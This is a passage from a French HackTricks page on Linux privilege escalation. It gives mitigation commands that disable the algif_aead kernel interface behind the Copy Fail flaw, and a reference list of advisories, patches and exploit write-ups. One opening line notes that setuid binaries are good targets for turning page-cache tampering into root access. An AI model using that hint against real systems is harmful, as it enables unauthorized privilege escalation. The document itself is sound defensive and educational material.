- les binaires setuid sont de bonnes cibles, car une modification limitée au cache de pages peut suffire à transformer un accès local initial en accès root

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Réduction de la surface d’attaque pour le chemin `algif_aead`

Si l’interface vulnérable est fournie par un module chargeable :<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Si elle est compilée dans le noyau, certains signalements indiquent que le blocage du chemin d’initialisation avec cette commande :<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

Ce type de mesure d’atténuation mérite aussi d’être retenu pour d’autres vulnérabilités LPE du noyau : si l’exploitation dépend d’une interface facultative spécifique, désactiver ou mettre cette interface sur liste noire peut interrompre le chemin d’exploitation avant même qu’une mise à niveau complète du noyau soit disponible.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [HTB Bamboo – détournement d’un script exécuté en tant que root dans un répertoire PaperCut modifiable par un utilisateur](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB : Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable : FAQ sur Copy Fail (CVE-2026-31431)](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Avis de divulgation d’Openwall oss-security concernant CVE-2026-31431](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Correctif Linux stable : crypto: algif_aead - Revenir au fonctionnement hors place](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — avis concernant CVE-2026-31431](https://copy.fail/)
- [7] [Rapport technique de Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [Dépôt / README de DirtyClone](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog : analyse et exploitation de la variante DirtyClone de Linux LPE (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Correctif Linux : net: skb: préserver `SKBFL_SHARED_FRAG` dans `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Mesure d’atténuation antérieure de Linux : définir `SKBFL_SHARED_FRAG` pour les paquets UDP avec splice (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — page de manuel Linux](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — page de manuel Linux](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — page de manuel Debian](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — Documentation du noyau Linux](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [Associations des applications MIME](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Spécification Shared MIME-info](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Spécification Desktop Entry](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Langage Kconfig](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Makefile de la cryptographie Linux](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001 : vulnérabilité du cache de pages AF_ALG du noyau Linux](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — page de manuel Linux](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — HTB : Nexus](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — page de manuel Linux](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [Documentation du générateur systemd](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — Ingénierie de détection Linux : mécanismes de persistance](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB : MakeSense](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
